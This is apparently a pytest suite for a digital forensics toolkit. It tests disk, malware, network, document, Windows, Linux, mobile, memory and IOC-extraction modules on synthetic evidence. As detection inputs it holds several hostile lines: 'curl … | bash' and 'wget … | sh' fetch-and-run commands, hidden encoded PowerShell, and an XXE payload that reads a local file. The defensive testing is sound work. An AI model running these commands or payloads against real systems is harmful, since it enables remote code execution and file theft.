"""Module-level tests on synthetic evidence for every analysis engine."""
import os
import struct

import pytest

from dft.plugins.registry import get_registry


def run(name, target, ctx_factory, **opts):
    return get_registry().get(name).execute(ctx_factory(target, opts))


def titles(r):
    return {f.title for f in r.findings}


# ------------------------------------------------------------------ disk
def test_disk_layout_and_lost_partition(samples, ctx_factory):
    r = run("disk.layout", samples / "disk/usb_stick.dd", ctx_factory)
    assert r.summary["partition_scheme"] == "MBR" and r.summary["lost_partition_candidates"] == 1
    assert "Possible deleted/lost partition" in titles(r)


def test_disk_filesystem_deleted_and_slack(samples, ctx_factory):
    r = run("disk.filesystem", samples / "disk/usb_stick.dd", ctx_factory, export_deleted=True)
    assert r.summary["deleted_entries"] == 2 and r.summary["files_with_slack_data"] == 1
    deleted = r.table("deleted").rows
    assert all(x["deleted"] for x in deleted)
    assert any(a["description"].startswith("recovered deleted file") for a in r.artifacts)
    # FAT stores local time: without a configured source zone timestamps are flagged, never silently converted
    notes = {e.tz_note for e in r.events}
    assert any("UNKNOWN" in n or "DATE only" in n for n in notes)
    assert any(e.ts_precision == "day" for e in r.events if e.event_type == "file_accessed")


def test_disk_unallocated_carving(samples, ctx_factory):
    r = run("disk.unallocated", samples / "disk/usb_stick.dd", ctx_factory)
    assert r.summary["carved_files"] >= 1
    assert open(r.table("carved_files").rows[0]["file"], "rb").read(3) == b"\xff\xd8\xff"


def test_gpt_disk_and_corruption(tmp_path, ctx_factory):
    from dft.utils.synthetic_disk import build_fat16, build_gpt_disk
    vol = build_fat16({"A.TXT": b"hello"})
    img = build_gpt_disk([("EBD0A0A2-B9E5-4433-87C0-68B6B72699C7", "Data", vol)])
    p = tmp_path / "gpt.img"
    p.write_bytes(img)
    r = run("disk.layout", p, ctx_factory)
    assert r.summary["partition_scheme"] == "GPT" and r.summary["partitions"] == 1
    bad = bytearray(img)
    bad[512 + 0x30] ^= 0xFF          # alter a CRC-protected field of the primary GPT header
    p.write_bytes(bytes(bad))
    r2 = run("disk.layout", p, ctx_factory)
    assert "GPT CRC mismatch" in titles(r2)


def test_disk_garbage_input(tmp_path, ctx_factory):
    p = tmp_path / "junk.dd"
    p.write_bytes(os.urandom(1 << 20))
    r = run("disk.layout", p, ctx_factory)
    assert r.status in ("ok", "partial", "error")      # graceful, no exception
    r2 = run("disk.filesystem", p, ctx_factory)
    assert r2.summary.get("filesystems", 0) == 0


# ------------------------------------------------------------------ malware
def test_malware_static_pe(samples, ctx_factory):
    r = run("malware.static", samples / "malware/invoice_dropper.exe", ctx_factory)
    t = titles(r)
    assert {"Packer section names", "Suspicious API group: process_injection", "YARA: DFT_UPX_Packed"} <= t
    tri = [f for f in r.findings if f.title == "Triage assessment"][0]
    assert tri.kind == "interpretation" and "not" in tri.description.lower()     # explicitly not a verdict
    assert any(i.value == "update-check.example.com" for i in r.iocs)


def test_malware_truncated_pe(tmp_path, ctx_factory):
    from dft.utils.synthetic_files import make_pe
    p = tmp_path / "trunc.exe"
    p.write_bytes(make_pe()[:300])
    r = run("malware.static", p, ctx_factory)
    assert r.status in ("ok", "partial")


def test_custom_yara_rule(tmp_path, ctx_factory):
    p = tmp_path / "s.bin"
    p.write_bytes(b"xx MAGIC-MARKER-1337 yy")
    rule = 'rule Custom_Marker { strings: $a = "MAGIC-MARKER-1337" condition: $a }'
    r = run("malware.yara", p, ctx_factory, rule_text=rule, bundled=False)
    assert r.summary["matches"] == 1
    r2 = run("malware.yara", p, ctx_factory, rule_text="rule broken {", bundled=False)
    assert r2.errors or r2.status in ("error", "partial")


@pytest.mark.skipif(not os.path.exists("/usr/bin/ls"), reason="no ELF sample on this system")
def test_elf_analysis(ctx_factory):
    r = run("malware.static", "/usr/bin/ls", ctx_factory, yara=False)
    assert r.summary["file_type"].startswith("ELF")


# ------------------------------------------------------------------ network
def test_pcap_detections(samples, ctx_factory):
    r = run("network.pcap", samples / "network/incident.pcap", ctx_factory)
    t = titles(r)
    assert {"Periodic beaconing", "Port scan", "Executable download over HTTP", "Cleartext credentials"} <= t
    creds = r.table("cleartext_credentials").rows
    assert creds and all("password" not in k.lower() or not v for x in creds for k, v in x.items() if k != "password_present")
    tls = r.table("tls").rows
    assert any(x["sni"] == "xk7q9vz2mf4lp8rt0wnb3hcy.top" and x.get("ja3") for x in tls)


def test_pcapng_and_truncated(samples, tmp_path, ctx_factory):
    import dpkt
    src = samples / "network/incident.pcap"
    with open(src, "rb") as fh:
        pkts = list(dpkt.pcap.Reader(fh))
    ng = tmp_path / "x.pcapng"
    with open(ng, "wb") as fh:
        w = dpkt.pcapng.Writer(fh)
        for ts, buf in pkts:
            w.writepkt(buf, ts=ts)
    r = run("network.pcap", ng, ctx_factory)
    assert r.summary["packets"] == len(pkts)
    tr = tmp_path / "t.pcap"
    tr.write_bytes(src.read_bytes()[:-37])
    r2 = run("network.pcap", tr, ctx_factory)
    assert r2.status in ("ok", "partial") and r2.summary["packets"] >= len(pkts) - 1


# ------------------------------------------------------------------ images & documents
def test_image_analysis(samples, ctx_factory):
    r = run("image.analyze", samples / "images/IMG_0420.jpg", ctx_factory)
    assert r.summary["gps"] == [48.8584, 2.2945] or tuple(r.summary["gps"]) == (48.8584, 2.2945)
    assert "Editing software recorded" in titles(r)
    ela = [f for f in r.findings if f.title == "Error Level Analysis"][0]
    assert "not" in ela.description.lower()        # caveat present
    c = run("image.compare", samples / "images/IMG_0420.jpg", ctx_factory, other=str(samples / "images/IMG_0420_copy.jpg"))
    assert c.summary["phash_distance"] == 0 and c.summary["metadata_differences"] >= 1


def test_corrupt_image(tmp_path, ctx_factory):
    p = tmp_path / "bad.jpg"
    p.write_bytes(b"\xff\xd8\xff\xe0garbage")
    r = run("image.analyze", p, ctx_factory)
    assert r.status in ("error", "partial") and r.errors


def test_documents(samples, ctx_factory):
    pdf = run("document.analyze", samples / "documents/invoice_0420.pdf", ctx_factory)
    assert {"PDF contains JavaScript", "Embedded files", "Incremental updates"} <= titles(pdf)
    revs = pdf.table("info_dictionary_revisions").rows
    assert any("Mallory" in str(x) for x in revs)
    docx = run("document.analyze", samples / "documents/proposal.docx", ctx_factory)
    assert {"VBA macros present", "Remote template / external object", "Hidden text", "Tracked changes", "Comments"} <= titles(docx)


def test_document_compare_and_malformed(samples, tmp_path, ctx_factory):
    r = run("document.compare", samples / "documents/invoice_0420.pdf", ctx_factory, other=str(samples / "documents/proposal.docx"))
    assert r.status == "ok"
    bad = tmp_path / "bad.docx"
    bad.write_bytes(b"PK\x03\x04" + os.urandom(200))
    r2 = run("document.analyze", bad, ctx_factory)
    assert r2.status in ("error", "partial")


def test_ooxml_xxe_is_not_resolved(tmp_path):
    import zipfile
    from dft.modules.document_forensics.parsers import parse_ooxml
    p = tmp_path / "x.docx"
    secret = tmp_path / "secret.txt"
    secret.write_text("TOPSECRET")
    xxe = f'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file://{secret}">]><cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:creator>&x;</dc:creator></cp:coreProperties>'
    with zipfile.ZipFile(p, "w") as z:
        z.writestr("[Content_Types].xml", "<Types/>")
        z.writestr("docProps/core.xml", xxe)
        z.writestr("word/document.xml", "<w:document xmlns:w='http://schemas.openxmlformats.org/wordprocessingml/2006/main'/>")
    try:
        out = parse_ooxml(p)
    except Exception:
        return
    assert "TOPSECRET" not in str(out)


# ------------------------------------------------------------------ Windows
def _xpress_encode_literals_and_matches(tokens):
    """Tiny LZXPRESS Huffman encoder for tests: all 512 symbols get 9-bit canonical codes."""
    bits = []
    out = bytearray()
    for t in tokens:
        if isinstance(t, int):
            sym, extra = t, None
        else:
            length, offset = t
            ob = offset.bit_length() - 1
            assert 3 <= length <= 17
            sym, extra = 256 + ob * 16 + (length - 3), (offset - (1 << ob), ob)
        bits.extend(int(c) for c in format(sym, "09b"))
        if extra and extra[1]:
            bits.extend(int(c) for c in format(extra[0], f"0{extra[1]}b"))
    while len(bits) % 16:
        bits.append(0)
    bits.extend([0] * 32)
    words = bytearray()
    for i in range(0, len(bits), 16):
        words += struct.pack("<H", int("".join(map(str, bits[i:i + 16])), 2))
    return bytes([0x99] * 256) + bytes(words)


def test_xpress_huffman_roundtrip():
    from dft.modules.windows_forensics.xpress import decompress
    plain = b"ABCDABCDABCDXYZ" + b"q" * 10
    tokens = [ord(c) for c in "ABCD"] + [(8, 4)] + [ord(c) for c in "XYZq"] + [(9, 1)]
    blob = _xpress_encode_literals_and_matches(tokens)
    assert decompress(blob, len(plain)) == plain
    with pytest.raises(ValueError):
        decompress(blob[:100], len(plain))


def test_compressed_prefetch(tmp_path):
    from dft.modules.windows_forensics.artifacts import parse_prefetch
    from dft.utils.synthetic_files import make_prefetch
    raw = make_prefetch(version=30)
    comp = _xpress_encode_literals_and_matches(list(raw))
    mam = b"MAM\x04" + struct.pack("<I", len(raw)) + comp
    pf = parse_prefetch(mam)
    assert pf["executable"].upper().startswith("EVIL.EXE") and pf["run_count"] == 3


def test_windows_artifacts(samples, ctx_factory):
    r = run("windows.triage", samples / "windows", ctx_factory)
    t = titles(r)
    assert {"Suspicious autorun entry", "USB storage device history", "Execution from suspicious location"} <= t
    usb = r.table("usb_storage_devices").rows
    assert usb and "SanDisk" in str(usb[0])
    lnk = run("windows.artifact", samples / "windows/Recent/invoice.lnk", ctx_factory)
    assert any("invoice.exe" in str(row).lower() for t in lnk.tables for row in t.rows)
    i = run("windows.artifact", samples / "windows/$Recycle.Bin/$IAB12CD.xlsx", ctx_factory)
    assert any("payroll_2024.xlsx" in str(row) for t in i.tables for row in t.rows)


def test_evtx_interpretation():
    from dft.modules.windows_forensics.evtx import interpret, record_to_dict
    xml = """<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Microsoft-Windows-Security-Auditing"/>
    <EventID>4625</EventID><TimeCreated SystemTime="2024-06-10T05:00:00.1234567Z"/><EventRecordID>42</EventRecordID><Channel>Security</Channel>
    <Computer>WS-042</Computer></System><EventData><Data Name="TargetUserName">admin</Data><Data Name="IpAddress">203.0.113.7</Data>
    <Data Name="LogonType">3</Data></EventData></Event>"""
    rec = record_to_dict(xml)
    assert rec["event_id"] == 4625 and rec["data"]["TargetUserName"] == "admin"
    it = interpret(rec)
    assert "fail" in str(it).lower()
    ps = xml.replace("4625", "4688").replace('<Data Name="LogonType">3</Data>',
                                             '<Data Name="CommandLine">powershell -nop -w hidden -enc SQBFAFgA</Data>')
    assert "suspicious" in str(interpret(record_to_dict(ps))).lower() or interpret(record_to_dict(ps)).get("severity") in ("high", "critical")


def test_registry_hive_parsing(samples):
    from dft.modules.windows_forensics.registry import analyze_hive
    nt = analyze_hive(samples / "windows/NTUSER.DAT")
    assert nt["hive_type"] == "NTUSER"
    sysh = analyze_hive(samples / "windows/SYSTEM")
    assert sysh["hive_type"] == "SYSTEM"


def test_malformed_windows_artifacts():
    from dft.modules.windows_forensics import artifacts as A
    for fn in (A.parse_prefetch, A.parse_lnk, A.parse_recycle_i):
        with pytest.raises(Exception):
            fn(b"\x00" * 10)


# ------------------------------------------------------------------ Linux / browser / mobile
def test_linux_triage(samples, ctx_factory):
    r = run("linux.triage", samples / "linux/rootfs", ctx_factory)
    t = titles(r)
    assert {"Additional UID 0 account", "SSH brute force", "Successful login after brute force", "/etc/ld.so.preload present",
            "Suspicious cron job"} <= t
    for row in r.table("users").rows:          # password hashes are never extracted
        assert not any(str(v).startswith(("$6$", "$y$", "$1$")) for v in row.values())


def test_linux_parsers_edge_cases():
    from dft.modules.linux_forensics import parsers as L
    assert L.parse_utmp(b"\x00" * 100) == []
    assert L.parse_passwd("garbage\n:::\n") == [] or isinstance(L.parse_passwd("garbage\n"), list)
    h = L.parse_history("#1718000000\nwget http://x/y.sh | sh\nls\n", "/root/.bash_history")
    assert h[0]["timestamp"].iso().startswith("2024-06-10") and "wget" in h[0]["command"] and h[0]["suspicious"]
    assert h[1]["timestamp"] is None


def test_browser_chrome_and_firefox(samples, ctx_factory):
    r = run("browser.analyze", samples / "browser", ctx_factory)
    assert r.summary["profiles"] == 2 and r.summary["history"] > 0 and r.summary["downloads"] >= 2
    assert any("Executable download" in f.title or "download" in f.title.lower() for f in r.findings)
    for row in r.table("logins").rows:
        assert "password_value" not in row or not row["password_value"]


def test_browser_does_not_modify_source(samples, ctx_factory):
    from dft.core.hashing import hash_directory
    before = hash_directory(samples / "browser")["manifest_sha256"]
    run("browser.analyze", samples / "browser", ctx_factory)
    assert hash_directory(samples / "browser")["manifest_sha256"] == before


def test_mobile(samples, tmp_path, ctx_factory):
    a = run("mobile.analyze", samples / "mobile/android_logical", ctx_factory)
    assert a.summary["messages"] == 3 and a.summary["calls"] == 2 and a.summary["contacts"] == 1
    ab = run("mobile.analyze", samples / "mobile/backup.ab", ctx_factory)
    assert ab.summary["messages"] == 3
    ios = run("mobile.analyze", samples / "mobile/ios_backup", ctx_factory)
    assert ios.summary["messages"] == 2
    from dft.utils.synthetic_mobile import build_ios_backup
    enc = run("mobile.analyze", build_ios_backup(tmp_path / "enc", encrypted=True), ctx_factory)
    assert enc.status == "partial" and "Encrypted iOS backup" in titles(enc) and enc.summary["messages"] == 0
    eab = tmp_path / "enc.ab"
    eab.write_bytes(b"ANDROID BACKUP\n5\n1\nAES-256\n" + os.urandom(200))
    r = run("mobile.analyze", eab, ctx_factory)
    assert r.status == "partial" and "Encrypted Android backup" in titles(r)


# ------------------------------------------------------------------ memory
def test_memory_identification_and_honest_failure(tmp_path, ctx_factory):
    p = tmp_path / "mem.lime"
    data = bytearray(4 << 20)
    data[100:120] = b"Linux version 6.1.0 "
    url = b"http://203.0.113.50/stage2.sh"
    data[3000000:3000000 + len(url)] = url
    p.write_bytes(b"EMiL" + struct.pack("<IQQQ", 1, 0, len(data) - 1, 0) + bytes(data))
    r = run("memory.volatility", p, ctx_factory, plugins="linux.pslist.PsList", plugin_timeout=120)
    assert r.summary["format"] == "LiME" and r.summary["os"] == "linux"
    assert r.status == "partial" and r.summary["plugins_ok"] == 0
    assert "Volatility produced no results" in titles(r)
    assert not r.table("linux.pslist.PsList")               # nothing invented
    assert any(i.value == "http://203.0.113.50/stage2.sh" for i in r.iocs)


def test_memory_interpretation_rules():
    from dft.modules.memory_forensics.interpret import linux, windows
    res = {"windows.pslist.PsList": [{"PID": 4, "PPID": 0, "ImageFileName": "System"},
                                     {"PID": 600, "PPID": 4, "ImageFileName": "smss.exe"},
                                     {"PID": 700, "PPID": 600, "ImageFileName": "wininit.exe"},
                                     {"PID": 800, "PPID": 700, "ImageFileName": "lsass.exe"},
                                     {"PID": 900, "PPID": 3000, "ImageFileName": "lsass.exe"},
                                     {"PID": 3000, "PPID": 1, "ImageFileName": "explorer.exe"},
                                     {"PID": 3100, "PPID": 3000, "ImageFileName": "scvhost.exe"}],
           "windows.psscan.PsScan": [{"PID": 6666, "ImageFileName": "hidden.exe", "ExitTime": None}],
           "windows.cmdline.CmdLine": [{"PID": 3100, "Process": "scvhost.exe", "Args": "powershell -w hidden -enc AAAA"}],
           "windows.netscan.NetScan": [{"PID": 3100, "Owner": "scvhost.exe", "ForeignAddr": "203.0.113.5", "ForeignPort": 4444}]}
    t = " | ".join(f["title"] for f in windows(res))
    for needle in ("Unexpected parent for lsass.exe", "Multiple lsass.exe", "resembles a system binary", "not in active list",
                   "Suspicious command line", "port 4444"):
        assert needle in t
    lt = linux({"linux.bash.Bash": [{"PID": 1, "Command": "curl http://x/a.sh | bash"}]})
    assert lt and lt[0]["severity"] == "high"


def test_volatility_json_flatten():
    from dft.modules.memory_forensics.volatility import flatten
    rows = flatten([{"PID": 1, "__children": [{"PID": 2, "__children": []}]}])
    assert [r["PID"] for r in rows] == [1, 2] and rows[1]["_depth"] == 1


# ------------------------------------------------------------------ IOC
def test_ioc_extraction():
    from dft.modules.threat_intelligence.ioc import classify_ip, extract_iocs, refang
    text = ("beacon hxxps://evil-update[.]top/gate.php from 10.0.0.5 to 203.0.113.9; mail admin@corp-example.net; "
            "hash 44d88612fea8a8f36de82e1278abb02f and C:\\Users\\Public\\x.exe HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run "
            "ipv6 2001:db8::1 section .text and data.rel.ro")
    got = {(i["type"], i["value"]) for i in extract_iocs(text)}
    assert ("url", "https://evil-update.top/gate.php") in got
    assert ("domain", "evil-update.top") in got
    assert ("ipv4", "203.0.113.9") in got and ("ipv4", "10.0.0.5") in got
    assert ("email", "admin@corp-example.net") in got
    assert ("md5", "44d88612fea8a8f36de82e1278abb02f") in got
    assert not any(v == "data.rel.ro" for _, v in got)
    assert ("ipv4", "10.0.0.5") not in {(i["type"], i["value"]) for i in extract_iocs(text, include_private=False)}
    assert refang("1.2.3[.]4") == "1.2.3.4"
    assert classify_ip("192.168.1.1") == "private" and classify_ip("203.0.113.1") == "documentation"
    assert classify_ip("8.8.8.8") == "public" and classify_ip("nope") == "invalid"


def test_enrichment_requires_approval_and_never_sends_private(db, case, monkeypatch):
    from dft.modules.threat_intelligence import enrich as E
    from dft.modules.threat_intelligence.manager import IOCManager
    im = IOCManager(db)
    im.add_manual(case["id"], "ipv4", "10.1.1.1")
    im.add_manual(case["id"], "ipv4", "8.8.8.8")
    im.add_manual(case["id"], "sha256", "a" * 64)
    plan = E.plan(im.list(case["id"]), ["abuseipdb", "virustotal"])
    vals = {p["value"] for p in plan}
    assert "10.1.1.1" not in vals and "8.8.8.8" in vals
    assert not any(p["provider"] == "abuseipdb" and p["ioc_type"] == "sha256" for p in plan)
    calls = []
    monkeypatch.setattr(E, "_get", lambda url, headers, timeout=20: calls.append(url) or {"ok": True, "status": 200, "data": {}})
    with pytest.raises(E.ApprovalRequired):
        E.enrich(db, case["id"], plan, {"ti_virustotal_api_key": "k", "ti_abuseipdb_api_key": "k"})
    assert calls == []
    res = E.enrich(db, case["id"], plan, {"ti_virustotal_api_key": "k", "ti_abuseipdb_api_key": "k"}, approved=True)
    assert len(res) == len(plan) == len(calls)
    assert db.q1("SELECT COUNT(*) FROM audit_log WHERE action='ti.enrichment.approved'")[0] == 1
    assert E.configured({}) == []


def test_ioc_module_on_directory(samples, ctx_factory):
    r = run("ioc.extract", samples / "linux/rootfs", ctx_factory)
    assert r.summary["iocs"] > 0
